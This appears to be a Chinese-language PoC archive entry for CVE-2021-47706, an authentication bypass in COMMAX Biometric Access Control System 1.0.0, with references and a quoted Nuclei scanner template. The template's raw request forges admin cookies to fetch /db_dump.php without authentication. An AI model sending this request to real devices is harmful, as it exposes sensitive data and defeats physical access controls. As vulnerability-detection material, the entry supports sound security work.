---
title: 'commax-biometric-auth-bypass: COMMAX Biometric Access Control System 1.0.0 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: COMMAX Biometric Access Control System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/commax-biometric-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/rATfA9kdli5vei_VI2rXUmub5VNeYQjq-cynVweEcuorXNozV02fhHccuINBmfYqaQkiLD2HqWcUST6d6GAsIQ1L_sYJ4_GFyIZUmM5JLiVnv5K-L3TZuS__S6qW1vvSXuGjjtq8nCfH5klURWEF
references:
- https://www.vulncheck.com/advisories/commax-biometric-access-control-system-authentication-bypass
- https://www.exploit-db.com/exploits/50206
- https://www.zeroscience.mk/advisories/ZSL-2021-5661.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-47706
- https://pentest-tools.com/vulnerabilities-exploits/commax-biometric-access-control-system-100-authentication-bypass_24778
- https://github.com/advisories/GHSA-wqx6-ghvg-724j
- https://access.redhat.com/security/cve/cve-2021-47706
- https://www.cvedetails.com/cve/CVE-2021-47706/
---

# commax-biometric-auth-bypass: COMMAX Biometric Access Control System 1.0.0 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rATfA9kdli5vei_VI2rXUmub5VNeYQjq-cynVweEcuorXNozV02fhHccuINBmfYqaQkiLD2HqWcUST6d6GAsIQ1L_sYJ4_GFyIZUmM5JLiVnv5K-L3TZuS__S6qW1vvSXuGjjtq8nCfH5klURWEF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：COMMAX Biometric Access Control System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

COMMAX Biometric Access Control System 1.0.0 suffers from an authentication bypass vulnerability. An unauthenticated attacker through cookie poisoning can bypass authentication and disclose sensitive information and circumvent physical controls in smart homes and buildings.

## PoC

```yaml
id: commax-biometric-auth-bypass

info:
  name: COMMAX Biometric Access Control System 1.0.0 - Authentication Bypass
  author: gy741
  severity: critical
  description: |
    COMMAX Biometric Access Control System 1.0.0 suffers from an authentication bypass vulnerability. An unauthenticated attacker through cookie poisoning can bypass authentication and disclose sensitive information and circumvent physical controls in smart homes and buildings.
  reference:
    - https://www.exploit-db.com/exploits/50206
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2021-5661.php
  metadata:
    max-request: 1
  tags: commax,auth-bypass,edb,vuln

http:
  - raw:
      - |
        GET /db_dump.php HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
        Referer: {{BaseURL}}/user_add.php
        Cookie: CMX_SAVED_ID=zero; CMX_ADMIN_ID=science; CMX_ADMIN_NM=liquidworm; CMX_ADMIN_LV=9; CMX_COMPLEX_NM=ZSL; CMX_COMPLEX_IP=2.5.1.0

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>::: COMMAX :::</title>"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 490a00463044022044535b875f7f2e249942e03eb6afc56e7365efa0cf250e98dc2f43d5e6cb710e02200c1d3f536afffc75025bbcfd9c54930a4b7ca4e65c1d30f9298d44adf8c77fe8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_commax-biometric-auth-bypass-commax-biometric-access-control-system-1-0-0-authentication-b.yaml`](../../pocs/2025/2025_commax-biometric-auth-bypass-commax-biometric-access-control-system-1-0-0-authentication-b.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/commax-biometric-auth-bypass.yaml
- https://www.vulncheck.com/advisories/commax-biometric-access-control-system-authentication-bypass
- https://www.exploit-db.com/exploits/50206
- https://www.zeroscience.mk/advisories/ZSL-2021-5661.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-47706
- https://pentest-tools.com/vulnerabilities-exploits/commax-biometric-access-control-system-100-authentication-bypass_24778
- https://github.com/advisories/GHSA-wqx6-ghvg-724j
- https://access.redhat.com/security/cve/cve-2021-47706
- https://www.cvedetails.com/cve/CVE-2021-47706/
